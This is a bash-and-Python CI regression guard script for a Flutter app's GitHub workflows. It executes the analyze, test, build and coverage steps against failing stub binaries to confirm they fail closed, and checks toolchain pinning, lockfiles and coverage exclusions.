#!/usr/bin/env bash
# Regression guards for Flutter release/build workflow wiring, including the
# fail-closed native release guard (INV-VERIFY-063).
set -uo pipefail

SCRIPT_DIR=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)
REPO_ROOT=${1:-"$(cd -- "$SCRIPT_DIR/.." && pwd)"}
STATUS=0

python3 - "$REPO_ROOT" <<'PY' || STATUS=1
from pathlib import Path
import json
import os
import re
import subprocess
import sys
import tempfile

root = Path(sys.argv[1])
failures: list[str] = []


def read(relative_path: str) -> str:
    path = root / relative_path
    if not path.is_file():
        failures.append(f"{relative_path}: file is missing")
        return ""
    return path.read_text()


def indented_block(text: str, marker: str, indent: int) -> str:
    lines = text.splitlines()
    try:
        start = lines.index(marker)
    except ValueError:
        return ""

    block = [lines[start]]
    for line in lines[start + 1 :]:
        if line.strip() and len(line) - len(line.lstrip()) <= indent:
            break
        block.append(line)
    return "\n".join(block)


def run_script(step: str) -> str:
    lines = step.splitlines()
    for start, line in enumerate(lines):
        match = re.match(r"^(\s*)run:\s*(.*?)\s*$", line)
        if not match:
            continue

        run_indent = len(match.group(1))
        value = match.group(2)
        if value not in ("|", "|-", "|+", ">", ">-", ">+"):
            if (
                len(value) >= 2
                and value[0] == value[-1]
                and value[0] in ("'", '"')
            ):
                return value[1:-1]
            return value

        body: list[str] = []
        body_indent: int | None = None
        for body_line in lines[start + 1 :]:
            current_indent = len(body_line) - len(body_line.lstrip())
            if body_line.strip() and current_indent <= run_indent:
                break
            if body_line.strip() and body_indent is None:
                body_indent = current_indent
            if body_indent is None:
                body.append("")
            else:
                body.append(body_line[body_indent:])
        return "\n".join(body)
    return ""


def masks_failure(script: str) -> bool:
    # Whitespace is optional around Bash control operators (`false||true`).
    return "||" in script


def executable(path: Path, body: str) -> None:
    path.write_text(body)
    path.chmod(0o755)


def require_failing_flutter_step(
    workflow_name: str,
    workflow: str,
    step_name: str,
    required_command: str,
) -> None:
    step = indented_block(workflow, f"      - name: {step_name}", 6)
    script = run_script(step)
    if required_command not in script:
        failures.append(
            f"{workflow_name}: {step_name} must run {required_command}"
        )
        return
    if "continue-on-error:" in step or masks_failure(script):
        failures.append(
            f"{workflow_name}: {step_name} must not mask Flutter's exit status"
        )
        return

    with tempfile.TemporaryDirectory(
        prefix=f"brightpath-{workflow_name}-{step_name}-"
    ) as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        executable(fake_bin / "flutter", "#!/bin/sh\nexit 53\n")
        result = subprocess.run(
            ["/bin/bash", "-c", script],
            cwd=root / "apps/flutter",
            env=os.environ | {"PATH": f"{fake_bin}:{os.environ['PATH']}"},
            capture_output=True,
            text=True,
        )
        if result.returncode == 0:
            failures.append(
                f"{workflow_name}: failing {step_name} command returns success"
            )


def require_failing_codegen_step(workflow_name: str, workflow: str) -> None:
    step_name = "Generate code (Drift, Freezed, Riverpod)"
    step = indented_block(workflow, f"      - name: {step_name}", 6)
    script = run_script(step)
    if script.strip() != "dart run build_runner build":
        failures.append(
            f"{workflow_name}: {step_name} must run the current build_runner command exactly"
        )
        return
    if "continue-on-error:" in step or masks_failure(script):
        failures.append(
            f"{workflow_name}: {step_name} must not mask code-generation failure"
        )
        return

    with tempfile.TemporaryDirectory(prefix=f"brightpath-{workflow_name}-codegen-") as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        executable(fake_bin / "dart", "#!/bin/sh\nexit 59\n")
        result = subprocess.run(
            ["/bin/bash", "-c", script],
            cwd=root / "apps/flutter",
            env=os.environ | {"PATH": f"{fake_bin}:{os.environ['PATH']}"},
            capture_output=True,
            text=True,
        )
        if result.returncode == 0:
            failures.append(
                f"{workflow_name}: failing {step_name} command returns success"
            )


def strict_analysis_issues(script: str, cwd: Path) -> list[str]:
    """Execute the real shell step against the analyzer's severity contract."""
    issues: list[str] = []
    with tempfile.TemporaryDirectory(prefix="brightpath-strict-analyzer-") as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        marker = Path(temp) / "analyzer-called"
        executable(
            fake_bin / "flutter",
            "#!/usr/bin/env python3\n"
            "import os, sys\n"
            "from pathlib import Path\n"
            "if sys.argv[1:2] != ['analyze']: raise SystemExit(97)\n"
            "Path(os.environ['ANALYZER_PROBE_MARKER']).touch()\n"
            "severity = os.environ['ANALYZER_PROBE_SEVERITY']\n"
            "if severity == 'clean': raise SystemExit(0)\n"
            "if severity != 'crash' and '--no-fatal-' + severity in sys.argv:\n"
            "    raise SystemExit(0)\n"
            "raise SystemExit(53)\n",
        )
        for severity in ("clean", "infos", "warnings", "crash"):
            marker.unlink(missing_ok=True)
            result = subprocess.run(
                ["/bin/bash", "-c", script],
                cwd=cwd,
                env=os.environ | {
                    "PATH": f"{fake_bin}:{os.environ['PATH']}",
                    "ANALYZER_PROBE_MARKER": str(marker),
                    "ANALYZER_PROBE_SEVERITY": severity,
                },
                capture_output=True,
                text=True,
            )
            if not marker.is_file():
                issues.append(f"{severity}: analyzer never ran")
            elif (result.returncode == 0) != (severity == "clean"):
                issues.append(f"{severity}: wrong analyzer gate status {result.returncode}")
    return issues


# These are executable mutations, not an assertion that the desired command
# text exists. A stub that always fails must not satisfy the clean case either.
analysis_cwd = root / "apps/flutter"
if strict_analysis_issues("flutter analyze", analysis_cwd):
    failures.append("strict analyzer guard rejects an intact command")
for mutant in (
    "flutter analyze --no-fatal-infos",
    "flutter analyze --no-fatal-warnings",
    "flutter analyze || true",
    "flutter analyze; true",
    "echo 'flutter analyze'",
    "exit 1",
):
    if not strict_analysis_issues(mutant, analysis_cwd):
        failures.append(f"strict analyzer guard accepts mutant: {mutant}")

for workflow_name in ("flutter-ci.yml", "ios-build.yml", "android-build.yml"):
    workflow = read(f".github/workflows/{workflow_name}")
    step = indented_block(workflow, "      - name: Analyze", 6)
    if "continue-on-error:" in step:
        failures.append(f"{workflow_name}: analysis must not continue on error")
    for issue in strict_analysis_issues(run_script(step), analysis_cwd):
        failures.append(f"{workflow_name}: strict analysis: {issue}")

local_mirror = read("scripts/ci-local-gates.sh")
local_analysis = re.search(
    r"^  FLUTTER_ANALYZE_OUT=.*?(?=^  FLUTTER_TEST_OUT=)",
    local_mirror,
    re.MULTILINE | re.DOTALL,
)
if not local_analysis:
    failures.append("ci-local-gates.sh: analyzer gate cannot be located")
else:
    for issue in strict_analysis_issues(
        'fail=0\n' + local_analysis.group() + '\nexit "$fail"', root,
    ):
        failures.append(f"ci-local-gates.sh: strict analysis: {issue}")


release = read(".github/workflows/flutter-release.yml")
if not re.search(
    r">\s*android/app/brightpath-release\.jks(?:\s|$)",
    release,
):
    failures.append(
        "flutter-release.yml: decoded keystore must be written to android/app/, "
        "where the :app Gradle module resolves storeFile"
    )
if "storeFile=brightpath-release.jks" not in release:
    failures.append(
        "flutter-release.yml: key.properties must name the keystore relative "
        "to the :app Gradle module"
    )

ios = read(".github/workflows/ios-build.yml")
for event in ("push", "pull_request"):
    trigger = indented_block(ios, f"  {event}:", 2)
    if not trigger:
        failures.append(f"ios-build.yml: {event} trigger is missing")
        continue
    for required_path in (
        "apps/flutter/**",
        "packages/dart-sdk/**",
        ".github/workflows/ios-build.yml",
    ):
        if required_path not in trigger:
            failures.append(
                f"ios-build.yml: {event} trigger does not cover {required_path}"
            )

require_failing_flutter_step(
    "ios-build.yml",
    ios,
    "Analyze",
    "flutter analyze",
)

ios_build = indented_block(
    ios, "      - name: Build iOS release (unsigned)", 6
)
if not ios_build:
    failures.append("ios-build.yml: unsigned release build step is missing")
else:
    if "flutter build ios" not in ios_build:
        failures.append(
            "ios-build.yml: unsigned release gate does not compile the iOS app"
        )
    if "continue-on-error:" in ios_build:
        failures.append(
            "ios-build.yml: unsigned release build must not use continue-on-error"
        )
    ios_run_script = run_script(ios_build)
    if masks_failure(ios_run_script):
        failures.append(
            "ios-build.yml: unsigned release build must not mask flutter's exit status"
        )
    if ios_run_script:
        with tempfile.TemporaryDirectory(prefix="brightpath-ios-guard-") as temp:
            fake_bin = Path(temp) / "bin"
            fake_bin.mkdir()
            fake_flutter = fake_bin / "flutter"
            executable(fake_flutter, "#!/bin/sh\nexit 29\n")
            result = subprocess.run(
                ["/bin/bash", "-c", ios_run_script],
                env=os.environ
                | {
                    "PATH": f"{fake_bin}:{os.environ['PATH']}",
                    "SUPABASE_URL": "https://fixture.invalid",
                    "SUPABASE_ANON_KEY": "fixture",
                    "API_BASE_URL": "https://fixture.invalid/api/v1",
                },
                capture_output=True,
                text=True,
            )
            if result.returncode == 0:
                failures.append(
                    "ios-build.yml: a failing flutter compiler still returns success"
                )

ios_native_tests = indented_block(
    ios, "      - name: Run native iOS unit tests", 6
)
if not ios_native_tests:
    failures.append("ios-build.yml: native RunnerTests step is missing")
else:
    ios_native_script = run_script(ios_native_tests)
    if (
        "xcodebuild" not in ios_native_script
        or "-only-testing:RunnerTests" not in ios_native_script
    ):
        failures.append(
            "ios-build.yml: native gate must execute only the RunnerTests target"
        )
    if (
        "continue-on-error:" in ios_native_tests
        or masks_failure(ios_native_script)
    ):
        failures.append(
            "ios-build.yml: native RunnerTests gate must fail closed"
        )
    if ios_native_script:
        with tempfile.TemporaryDirectory(
            prefix="brightpath-ios-native-guard-"
        ) as temp:
            fake_bin = Path(temp) / "bin"
            fake_bin.mkdir()
            executable(fake_bin / "pod", "#!/bin/sh\nexit 0\n")
            executable(
                fake_bin / "xcrun",
                "#!/bin/sh\n"
                "if [ \"${1:-}\" = simctl ]; then\n"
                "  echo 'iPhone 16 (11111111-1111-4111-8111-111111111111) (Shutdown)'\n"
                "fi\n"
                "exit 0\n",
            )
            executable(fake_bin / "xcodebuild", "#!/bin/sh\nexit 37\n")
            result = subprocess.run(
                ["/bin/bash", "-c", ios_native_script],
                cwd=root / "apps/flutter",
                env=os.environ
                | {"PATH": f"{fake_bin}:{os.environ['PATH']}"},
                capture_output=True,
                text=True,
            )
            if result.returncode == 0:
                failures.append(
                    "ios-build.yml: failing native RunnerTests still return success"
                )

ios_upload = indented_block(
    ios, "      - name: Upload iOS build artifact", 6
)
if "if-no-files-found: error" not in ios_upload:
    failures.append(
        "ios-build.yml: missing iOS output must fail artifact upload"
    )

ios_flutter_tests = indented_block(
    ios, "      - name: Run unit & widget tests", 6
)
ios_flutter_test_script = run_script(ios_flutter_tests)
if "flutter test --no-pub" not in ios_flutter_test_script:
    failures.append("ios-build.yml: Flutter unit/widget test step is missing")
elif (
    "continue-on-error:" in ios_flutter_tests
    or masks_failure(ios_flutter_test_script)
):
    failures.append("ios-build.yml: Flutter unit/widget tests must fail closed")
else:
    with tempfile.TemporaryDirectory(
        prefix="brightpath-ios-flutter-test-guard-"
    ) as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        executable(fake_bin / "flutter", "#!/bin/sh\nexit 43\n")
        result = subprocess.run(
            ["/bin/bash", "-c", ios_flutter_test_script],
            cwd=root / "apps/flutter",
            env=os.environ | {"PATH": f"{fake_bin}:{os.environ['PATH']}"},
            capture_output=True,
            text=True,
        )
        if result.returncode == 0:
            failures.append(
                "ios-build.yml: failing Flutter unit/widget tests return success"
            )

flutter_ci = read(".github/workflows/flutter-ci.yml")
android = read(".github/workflows/android-build.yml")
for event in ("push", "pull_request"):
    trigger = indented_block(android, f"  {event}:", 2)
    if not trigger:
        failures.append(f"android-build.yml: {event} trigger is missing")
        continue
    for required_path in (
        "apps/flutter/**",
        "packages/dart-sdk/**",
        ".github/workflows/android-build.yml",
    ):
        if required_path not in trigger:
            failures.append(
                f"android-build.yml: {event} trigger does not cover {required_path}"
            )

require_failing_flutter_step(
    "android-build.yml",
    android,
    "Analyze",
    "flutter analyze",
)

flutter_version_file = read("apps/flutter/.fvmrc")
try:
    pinned_flutter_version = json.loads(flutter_version_file).get("flutter", "")
except json.JSONDecodeError:
    pinned_flutter_version = ""
if not re.fullmatch(r"\d+\.\d+\.\d+", pinned_flutter_version):
    failures.append("apps/flutter/.fvmrc: exact Flutter release is missing")

for workflow_name, workflow_text in (
    ("flutter-ci.yml", flutter_ci),
    ("ios-build.yml", ios),
    ("android-build.yml", android),
    ("flutter-release.yml", release),
):
    if "channel: master" in workflow_text or "channel: 'master'" in workflow_text:
        failures.append(f"{workflow_name}: mutable Flutter master channel is forbidden")
    if "channel: stable" not in workflow_text and "channel: 'stable'" not in workflow_text:
        failures.append(f"{workflow_name}: Flutter stable channel is not selected")
    if "flutter-version-file: apps/flutter/.fvmrc" not in workflow_text:
        failures.append(
            f"{workflow_name}: Flutter toolchain is not bound to apps/flutter/.fvmrc"
        )
    require_failing_codegen_step(workflow_name, workflow_text)

sdk_generator = read("scripts/mobile-dart-sdk.sh")
mobile_sdk_lock = root / "packages/dart-sdk/mobile/pubspec.lock"
if not mobile_sdk_lock.is_file() or mobile_sdk_lock.stat().st_size == 0:
    failures.append("mobile Dart SDK: committed pubspec.lock is missing")
elif subprocess.run(
    ["git", "ls-files", "--error-unmatch", "packages/dart-sdk/mobile/pubspec.lock"],
    cwd=root,
    capture_output=True,
).returncode != 0:
    failures.append("mobile Dart SDK: pubspec.lock is not tracked")
if "dart pub get --enforce-lockfile" not in sdk_generator:
    failures.append(
        "mobile-dart-sdk.sh: generated dependencies are not enforced by pubspec.lock"
    )
if re.search(r"--exclude=pubspec\.lock", sdk_generator):
    failures.append(
        "mobile-dart-sdk.sh: pubspec.lock must be part of the generated contract"
    )

for event in ("push", "pull_request"):
    trigger = indented_block(flutter_ci, f"  {event}:", 2)
    for required_path in (
        "backend/openapi.json",
        "openapitools.json",
        "packages/dart-sdk/**",
        "scripts/mobile-dart-sdk.sh",
        "scripts/mobile-dart-sdk/**",
        ".github/workflows/flutter-ci.yml",
    ):
        if required_path not in trigger:
            failures.append(
                f"flutter-ci.yml: {event} paths must include {required_path}"
            )

sdk_freshness = indented_block(
    flutter_ci, "      - name: Verify generated mobile OpenAPI contract is fresh", 6
)
sdk_freshness_script = run_script(sdk_freshness)
if "bash scripts/mobile-dart-sdk.sh --check" not in sdk_freshness_script:
    failures.append(
        "flutter-ci.yml: generated mobile OpenAPI freshness check is missing"
    )
if (
    "continue-on-error:" in sdk_freshness
    or masks_failure(sdk_freshness_script)
):
    failures.append(
        "flutter-ci.yml: generated mobile OpenAPI freshness check must fail closed"
    )
if sdk_freshness_script:
    with tempfile.TemporaryDirectory(
        prefix="brightpath-mobile-sdk-guard-"
    ) as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        executable(fake_bin / "bash", "#!/bin/sh\nexit 41\n")
        result = subprocess.run(
            ["/bin/bash", "-c", sdk_freshness_script],
            cwd=root,
            env=os.environ | {"PATH": f"{fake_bin}:{os.environ['PATH']}"},
            capture_output=True,
            text=True,
        )
        if result.returncode == 0:
            failures.append(
                "flutter-ci.yml: failing generated-contract check returns success"
            )

legacy_sdk_freshness = indented_block(
    flutter_ci, "      - name: Verify complete legacy OpenAPI contract is fresh", 6
)
legacy_sdk_script = run_script(legacy_sdk_freshness)
for required_command in (
    "node --test packages/dart-sdk/tool/contract_surface.test.mjs",
    "bash packages/dart-sdk/tool/regenerate_contract_apis.sh --check",
):
    if required_command not in legacy_sdk_script:
        failures.append(
            f"flutter-ci.yml: complete legacy OpenAPI check must run {required_command}"
        )
if (
    "continue-on-error:" in legacy_sdk_freshness
    or masks_failure(legacy_sdk_script)
):
    failures.append(
        "flutter-ci.yml: complete legacy OpenAPI freshness check must fail closed"
    )
if legacy_sdk_script:
    with tempfile.TemporaryDirectory(
        prefix="brightpath-legacy-sdk-guard-"
    ) as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        executable(fake_bin / "node", "#!/bin/sh\nexit 43\n")
        result = subprocess.run(
            ["/bin/bash", "-c", legacy_sdk_script],
            cwd=root,
            env=os.environ | {"PATH": f"{fake_bin}:{os.environ['PATH']}"},
            capture_output=True,
            text=True,
        )
        if result.returncode == 0:
            failures.append(
                "flutter-ci.yml: failing complete legacy contract check returns success"
            )

flutter_tests = indented_block(
    flutter_ci, "      - name: Test with coverage", 6
)
flutter_test_script = run_script(flutter_tests)
if "flutter test --no-pub --coverage" not in flutter_test_script:
    failures.append("flutter-ci.yml: Flutter coverage test step is missing")
elif (
    "continue-on-error:" in flutter_tests
    or masks_failure(flutter_test_script)
):
    failures.append("flutter-ci.yml: Flutter coverage tests must fail closed")
else:
    with tempfile.TemporaryDirectory(
        prefix="brightpath-flutter-test-guard-"
    ) as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        executable(fake_bin / "flutter", "#!/bin/sh\nexit 47\n")
        result = subprocess.run(
            ["/bin/bash", "-c", flutter_test_script],
            cwd=root / "apps/flutter",
            env=os.environ | {"PATH": f"{fake_bin}:{os.environ['PATH']}"},
            capture_output=True,
            text=True,
        )
        if result.returncode == 0:
            failures.append(
                "flutter-ci.yml: failing Flutter coverage tests return success"
            )

# `flutter test --coverage` writes an lcov record only for libraries some test
# imported, so a file nothing imports is absent from lcov.info and the 90% floor
# divides by a denominator that shrinks as untested code lands. The workflow
# closes that by generating a test which imports every library under lib/; these
# guards run that generator against a fixture tree and check it really covers
# the whole surface.
coverage_surface_name = "Generate the coverage surface (real denominator)"
coverage_surface = indented_block(
    flutter_ci, f"      - name: {coverage_surface_name}", 6
)
coverage_surface_script = run_script(coverage_surface)
if not coverage_surface_script:
    failures.append(
        "flutter-ci.yml: nothing loads every lib/ library before the coverage "
        "run, so untested files stay out of lcov.info and the coverage floor "
        "cannot fail when untested code is added"
    )
else:
    if "continue-on-error:" in coverage_surface or masks_failure(
        coverage_surface_script
    ):
        failures.append(
            "flutter-ci.yml: coverage surface generation must fail closed"
        )
    if flutter_ci.index(f"- name: {coverage_surface_name}") > flutter_ci.index(
        "- name: Test with coverage"
    ):
        failures.append(
            "flutter-ci.yml: the coverage surface must be generated before the "
            "coverage run, or the generated test never executes"
        )

    with tempfile.TemporaryDirectory(
        prefix="brightpath-coverage-surface-"
    ) as temp:
        fixture = Path(temp) / "app"
        (fixture / "lib" / "nested").mkdir(parents=True)
        (fixture / "lib" / "split").mkdir(parents=True)
        (fixture / "test").mkdir()
        (fixture / "pubspec.yaml").write_text("name: brightpath\n")
        # Imported by a test today.
        (fixture / "lib" / "covered.dart").write_text("int one() => 1;\n")
        # The regression: a library no test mentions.
        (fixture / "lib" / "nested" / "untested.dart").write_text(
            "int two() => 2;\n"
        )
        # A part file cannot be imported; it loads with its owning library.
        (fixture / "lib" / "split" / "owner.dart").write_text(
            "part 'piece.dart';\n\nint three() => 3;\n"
        )
        (fixture / "lib" / "split" / "piece.dart").write_text(
            "part of 'owner.dart';\n\nint four() => 4;\n"
        )
        result = subprocess.run(
            ["/bin/bash", "-c", coverage_surface_script],
            cwd=fixture,
            capture_output=True,
            text=True,
        )
        generated = sorted((fixture / "test").glob("*_test.dart"))
        if result.returncode != 0 or not generated:
            failures.append(
                "flutter-ci.yml: coverage surface generator produced no test "
                f"file (exit {result.returncode}): {result.stderr.strip()}"
            )
        else:
            body = generated[0].read_text()
            imported = set(
                re.findall(
                    r"^import 'package:brightpath/([^']+)'", body, re.MULTILINE
                )
            )
            expected_imports = {
                "covered.dart",
                "nested/untested.dart",
                "split/owner.dart",
            }
            if imported != expected_imports:
                failures.append(
                    "flutter-ci.yml: coverage surface imports "
                    f"{sorted(imported)} but every non-part library under lib/ "
                    f"must be loaded: {sorted(expected_imports)}"
                )
            if "void main()" not in body or "test(" not in body:
                failures.append(
                    "flutter-ci.yml: the generated coverage surface is not a "
                    "runnable test, so flutter test never loads those libraries"
                )

    # A generator that silently emits nothing would restore the original hole,
    # so an empty surface has to be an error rather than a green step.
    with tempfile.TemporaryDirectory(
        prefix="brightpath-coverage-surface-empty-"
    ) as temp:
        empty = Path(temp) / "app"
        (empty / "lib").mkdir(parents=True)
        (empty / "test").mkdir()
        (empty / "pubspec.yaml").write_text("name: brightpath\n")
        result = subprocess.run(
            ["/bin/bash", "-c", coverage_surface_script],
            cwd=empty,
            capture_output=True,
            text=True,
        )
        if result.returncode == 0:
            failures.append(
                "flutter-ci.yml: coverage surface generator reports success "
                "with no library imported"
            )

# The coverage floor must exclude only generated gen-l10n output, not every
# hand-written file whose name happens to contain "l10n". It must also keep no
# stale exemption whose named source has disappeared: an exclusion list is a
# contract over concrete files, not historical prose.
coverage_floor_name = "Enforce coverage floor (no-regression guard)"
coverage_floor = indented_block(
    flutter_ci, f"      - name: {coverage_floor_name}", 6
)
coverage_floor_script = run_script(coverage_floor)
if not coverage_floor_script:
    failures.append("flutter-ci.yml: coverage-floor script is missing")
else:
    if "continue-on-error:" in coverage_floor or re.search(
        r"(?:^|\n)\s*[^#\n]+\|\|\s*(?:true|echo)\b", coverage_floor_script
    ):
        failures.append("flutter-ci.yml: coverage floor must fail closed")

    with tempfile.TemporaryDirectory(prefix="brightpath-flutter-l10n-floor-") as temp:
        fixture = Path(temp)
        (fixture / "coverage").mkdir()
        # Ordinary code is exactly 90%; generated localization output is
        # uncovered and must be excluded. The hand-written invoice helper is
        # also uncovered and MUST lower the denominator/result below 90%.
        (fixture / "coverage" / "lcov.info").write_text(
            "SF:lib/ordinary.dart\nLF:10\nLH:9\nend_of_record\n"
            "SF:lib/l10n/app_localizations_en.dart\nLF:100\nLH:0\nend_of_record\n"
            "SF:lib/features/payments/invoice_status_l10n.dart\nLF:10\nLH:0\nend_of_record\n"
        )
        result = subprocess.run(
            ["/bin/bash", "-c", coverage_floor_script],
            cwd=fixture,
            capture_output=True,
            text=True,
        )
        if result.returncode == 0:
            failures.append(
                "flutter-ci.yml: hand-written *_l10n.dart code is excluded from "
                "the coverage denominator"
            )

    stale_generated_patterns = [
        "/l10n/",
        r"\.config\.dart$",
        r"\.gr\.dart$",
        r"\.freezed\.dart$",
    ]
    for stale in stale_generated_patterns:
        if stale in coverage_floor_script:
            failures.append(
                f"flutter-ci.yml: stale/overbroad generated exclusion remains: {stale}"
            )

    # Parse every AWK generated-file alternative and bind it to a concrete
    # output in the current corpus. Ignored build_runner output is represented
    # by its checked-in `part '...g.dart'` declaration, so this also works in a
    # clean checkout before generation runs. A new dead suffix cannot become a
    # permanent exemption merely by avoiding the historical deny-list above.
    gen_match = re.search(r"gen\s*=\s*\((.*?)\);", coverage_floor_script, re.DOTALL)
    if not gen_match:
        failures.append("flutter-ci.yml: generated-source exclusion list is unreadable")
    else:
        patterns = re.findall(
            r"\$0\s*~\s*/((?:\\.|[^/])*)/",
            gen_match.group(1),
        )
        subjects: set[str] = set()
        flutter_lib = root / "apps/flutter/lib"
        for source in flutter_lib.rglob("*.dart"):
            relative = source.relative_to(flutter_lib).as_posix()
            subjects.add(f"SF:lib/{relative}")
            for part in re.findall(
                r"\bpart\s+['\"]([^'\"]+\.g\.dart)['\"]\s*;",
                source.read_text(),
            ):
                parent = source.parent.relative_to(flutter_lib).as_posix()
                prefix = "" if parent == "." else f"{parent}/"
                subjects.add(f"SF:lib/{prefix}{part}")
        for pattern in patterns:
            python_pattern = pattern.replace(r"[\/\\]", "/").replace(r"\/", "/")
            try:
                resolves = any(re.search(python_pattern, subject) for subject in subjects)
            except re.error as error:
                failures.append(
                    f"flutter-ci.yml: invalid generated exclusion /{pattern}/: {error}"
                )
                continue
            if not resolves:
                failures.append(
                    f"flutter-ci.yml: generated exclusion /{pattern}/ resolves to no output"
                )

    unreach_match = re.search(
        r"unreach\s*=\s*\(\$0\s*~\s*/\[\\/\\\\\]\(([^)]+)\)",
        coverage_floor_script,
    )
    if not unreach_match:
        failures.append("flutter-ci.yml: unreachable-source exclusion list is unreadable")
    else:
        for name in unreach_match.group(1).split("|"):
            matches = list((root / "apps/flutter/lib").rglob(f"{name}.dart"))
            if not matches:
                failures.append(
                    f"flutter-ci.yml: unreachable exclusion {name}.dart resolves to no source"
                )

release_bundle_name = "Build App Bundle (the format Play actually requires)"
require_failing_flutter_step(
    "flutter-ci.yml",
    flutter_ci,
    release_bundle_name,
    "flutter build appbundle --release",
)
release_bundle = indented_block(
    flutter_ci, f"      - name: {release_bundle_name}", 6
)
release_bundle_script = run_script(release_bundle)
compile_signing_opt_ins = re.findall(
    r"^\s+BRIGHTPATH_ALLOW_NON_PUBLISHABLE_RELEASE:\s*['\"]?true['\"]?\s*$",
    flutter_ci,
    flags=re.MULTILINE,
)
if len(compile_signing_opt_ins) != 1:
    failures.append(
        "flutter-ci.yml: non-publishable release opt-in must appear exactly once"
    )
if not re.search(
    r"^\s+BRIGHTPATH_ALLOW_NON_PUBLISHABLE_RELEASE:\s*['\"]?true['\"]?\s*$",
    release_bundle,
    flags=re.MULTILINE,
):
    failures.append(
        "flutter-ci.yml: release AAB compile check must explicitly opt into "
        "non-publishable signing"
    )
if "--no-pub" in release_bundle_script:
    failures.append(
        "flutter-ci.yml: release AAB must regenerate production plugin wiring; "
        "--no-pub can reuse the dev-only integration_test registrant"
    )
elif release_bundle_script:
    with tempfile.TemporaryDirectory(
        prefix="brightpath-release-plugin-refresh-"
    ) as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        marker = Path(temp) / "production-plugin-wiring-refreshed"
        executable(
            fake_bin / "flutter",
            "#!/bin/sh\n"
            "if [ \"$*\" != 'build appbundle --release' ]; then exit 67; fi\n"
            ': > "$PLUGIN_REFRESH_MARKER"\n',
        )
        result = subprocess.run(
            ["/bin/bash", "-c", release_bundle_script],
            cwd=root / "apps/flutter",
            env=os.environ
            | {
                "PATH": f"{fake_bin}:{os.environ['PATH']}",
                "PLUGIN_REFRESH_MARKER": str(marker),
                "BRIGHTPATH_ALLOW_NON_PUBLISHABLE_RELEASE": "true",
            },
            capture_output=True,
            text=True,
        )
        if result.returncode != 0 or not marker.is_file():
            failures.append(
                "flutter-ci.yml: release AAB step does not refresh production plugin wiring"
            )

flutter_app_lock = root / "apps/flutter/pubspec.lock"
if not flutter_app_lock.is_file() or flutter_app_lock.stat().st_size == 0:
    failures.append("Flutter app: committed pubspec.lock is missing")
elif subprocess.run(
    ["git", "ls-files", "--error-unmatch", "apps/flutter/pubspec.lock"],
    cwd=root,
    capture_output=True,
).returncode != 0:
    failures.append("Flutter app: pubspec.lock is not tracked")

# INV-VERIFY-063: publishing is fail-closed on an approved native release
# profile, a missing SENTRY_DSN fails, and builds are obfuscated with symbols
# uploaded. The workflow is parsed structurally (comments and key order do not
# count) and its run scripts are executed against fakes, not grepped.
KEY_LINE = re.compile(
    r"""^(?:'([^']*)'|"([^"]*)"|([^\s'"#\[{\-][^:]*?))\s*:(?:\s+(.*))?$"""
)
BLOCK_SCALAR = re.compile(r"[|>][+-]?[0-9]?")
FLOW_MARKER = "__flow_mapping__"


def strip_comment(text: str) -> str:
    quote = None
    for index, char in enumerate(text):
        if quote:
            if char == quote:
                quote = None
        elif char in "'\"":
            quote = char
        elif char == "#" and (index == 0 or text[index - 1].isspace()):
            return text[:index].rstrip()
    return text.rstrip()


def yaml_scalar(value: str):
    value = value.strip()
    if len(value) >= 2 and value[0] == value[-1] and value[0] in "'\"":
        return value[1:-1]
    if value.startswith("[") and value.endswith("]"):
        inner = value[1:-1].strip()
        return [yaml_scalar(part) for part in inner.split(",")] if inner else []
    if value.startswith("{"):
        return {FLOW_MARKER: value}
    if value in ("true", "false"):
        return value == "true"
    return value


def mini_yaml(text: str):
    """Block-style YAML subset used by the workflows; raises ValueError."""
    raw = text.splitlines()

    def indent_of(line: str) -> int:
        return len(line) - len(line.lstrip(" "))

    def is_dash(line: str) -> bool:
        stripped = line.strip()
        return stripped == "-" or stripped.startswith("- ")

    def skip(i: int) -> int:
        while i < len(raw) and (not raw[i].strip() or raw[i].lstrip().startswith("#")):
            i += 1
        return i

    def node(i: int):
        i = skip(i)
        if i >= len(raw):
            return None, i
        if is_dash(raw[i]):
            return sequence(i, indent_of(raw[i]))
        return mapping(i, indent_of(raw[i]))

    def mapping(i: int, indent: int):
        result: dict = {}
        while True:
            i = skip(i)
            if i >= len(raw) or indent_of(raw[i]) < indent or (
                indent_of(raw[i]) == indent and is_dash(raw[i])
            ):
                return result, i
            if indent_of(raw[i]) > indent:
                raise ValueError(f"unexpected indentation: {raw[i]!r}")
            match = KEY_LINE.match(strip_comment(raw[i].strip()))
            if not match:
                raise ValueError(f"unparseable line: {raw[i]!r}")
            key = next(g for g in match.groups()[:3] if g is not None)
            value = (match.group(4) or "").strip()
            if key in result:
                raise ValueError(f"duplicate key {key!r}")
            i += 1
            if BLOCK_SCALAR.fullmatch(value):
                body = []
                while i < len(raw) and (not raw[i].strip() or indent_of(raw[i]) > indent):
                    body.append(raw[i])
                    i += 1
                widths = [indent_of(b) for b in body if b.strip()]
                base = min(widths) if widths else 0
                result[key] = "\n".join(b[base:] for b in body)
            elif value == "":
                j = skip(i)
                if j < len(raw) and (
                    indent_of(raw[j]) > indent
                    or (indent_of(raw[j]) == indent and is_dash(raw[j]))
                ):
                    result[key], i = node(j)
                else:
                    result[key] = None
            else:
                result[key] = yaml_scalar(value)

    def sequence(i: int, indent: int):
        items: list = []
        while True:
            i = skip(i)
            if i >= len(raw) or indent_of(raw[i]) != indent or not is_dash(raw[i]):
                return items, i
            rest = raw[i].lstrip()[1:]
            body = rest.lstrip(" ")
            child_indent = indent + 1 + len(rest) - len(body)
            if not body or body.startswith("#"):
                item, i = node(i + 1)
                items.append(item)
            elif KEY_LINE.match(strip_comment(body)):
                raw[i] = " " * child_indent + body
                item, i = mapping(i, child_indent)
                items.append(item)
            else:
                items.append(yaml_scalar(strip_comment(body)))
                i += 1

    document, _ = node(0)
    return document


def resolve_secrets(value, secrets: dict) -> str:
    return re.sub(
        r"\$\{\{\s*secrets\.(\w+)\s*\}\}",
        lambda found: secrets.get(found.group(1), ""),
        str(value),
    )


